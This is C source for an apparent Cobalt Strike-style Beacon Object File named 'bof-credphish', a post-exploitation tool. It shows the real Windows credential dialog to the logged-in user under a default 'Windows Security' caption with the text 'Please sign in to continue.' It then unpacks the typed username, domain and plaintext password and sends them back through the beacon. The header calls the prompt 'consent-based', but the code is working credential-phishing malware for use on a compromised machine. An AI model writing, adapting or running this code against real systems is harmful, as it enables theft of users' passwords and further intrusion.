/*
 * bof-credphish [caption] [message]
 *
 * Present the native Windows credential dialog to the interactive user and
 * return whatever was typed.  This is a consent-based prompt: nothing is
 * injected and no window is spoofed.  It only works from an interactive
 * session (not session 0 / a service context).
 *
 * The captured credential is the command's output, so it is printed once.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#ifndef CRED_PACK_PROTECTED_CREDENTIALS
#define CRED_PACK_PROTECTED_CREDENTIALS 0x1
#endif
#ifndef CRED_PACK_GENERIC_CREDENTIALS
#define CRED_PACK_GENERIC_CREDENTIALS 0x2
#endif

void go(char *args, int alen)
{
    datap parser;
    char *caption, *message;
    int clen = 0, mlen = 0;
    wchar_t wcaption[256], wmessage[512];
    CREDUI_INFOW info;
    ULONG authpkg = 0, outsize = 0;
    PVOID outbuf = NULL;
    BOOL save = FALSE;
    DWORD rc;
    WCHAR user[512], domain[512], pass[512];
    DWORD usize, dsize, psize;
    char auser[512], adomain[512], apass[512];

    BeaconDataParse(&parser, args, alen);
    caption = BeaconDataExtract(&parser, &clen);
    message = BeaconDataExtract(&parser, &mlen);
    if (!caption || !caption[0]) caption = "Windows Security";
    if (!message || !message[0]) message = "Please sign in to continue.";

    bof_a2w(caption, wcaption, 256);
    bof_a2w(message, wmessage, 512);

    bof_memzero(&info, sizeof(info));
    info.cbSize = sizeof(info);
    info.hwndParent = NULL;
    info.pszMessageText = wmessage;
    info.pszCaptionText = wcaption;
    info.hbmBanner = NULL;

    BeaconPrintf(CALLBACK_OUTPUT, "================ Credential prompt ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] caption: %s\n", caption);

    rc = CREDUI$CredUIPromptForWindowsCredentialsW(
            &info, 0, &authpkg, NULL, 0, &outbuf, &outsize, &save,
            CREDUIWIN_GENERIC);
    if (rc != ERROR_SUCCESS) {
        if (rc == ERROR_CANCELLED)
            bof_error_text("CredUIPromptForWindowsCredentials",
                           "the user cancelled the prompt");
        else
            bof_error_win32("CredUIPromptForWindowsCredentials", rc,
                            "the dialog could not be shown; an interactive desktop is required");
        return;
    }
    if (!outbuf || !outsize) {
        bof_error_text("CredUIPromptForWindowsCredentials",
                       "the dialog returned no credential buffer");
        return;
    }

    usize = sizeof(user);
    dsize = sizeof(domain);
    psize = sizeof(pass);
    bof_memzero(user, sizeof(user));
    bof_memzero(domain, sizeof(domain));
    bof_memzero(pass, sizeof(pass));

    if (!CREDUI$CredUnPackAuthenticationBufferW(
            CRED_PACK_PROTECTED_CREDENTIALS, outbuf, outsize,
            user, &usize, domain, &dsize, pass, &psize)) {
        DWORD err = KERNEL32$GetLastError();
        /* Retry without the protected-credential flag for older providers. */
        if (!CREDUI$CredUnPackAuthenticationBufferW(
                CRED_PACK_GENERIC_CREDENTIALS, outbuf, outsize,
                user, &usize, domain, &dsize, pass, &psize)) {
            bof_error_win32("CredUnPackAuthenticationBuffer", err,
                            "the dialog returned a buffer this API cannot unpack");
            OLE32$CoTaskMemFree(outbuf);
            return;
        }
    }

    bof_w2a(user, auser, sizeof(auser));
    bof_w2a(domain, adomain, sizeof(adomain));
    bof_w2a(pass, apass, sizeof(apass));

    BeaconPrintf(CALLBACK_OUTPUT, "[+] credential captured\n");
    BeaconPrintf(CALLBACK_OUTPUT, "  domain   : %s\n", adomain[0] ? adomain : "(none)");
    BeaconPrintf(CALLBACK_OUTPUT, "  username : %s\n", auser[0] ? auser : "(empty)");
    BeaconPrintf(CALLBACK_OUTPUT, "  password : %s\n", apass[0] ? apass : "(empty)");
    BeaconPrintf(CALLBACK_OUTPUT, "  saved    : %s\n", save ? "yes" : "no");

    bof_memzero(pass, sizeof(pass));
    bof_memzero(apass, sizeof(apass));
    OLE32$CoTaskMemFree(outbuf);
}
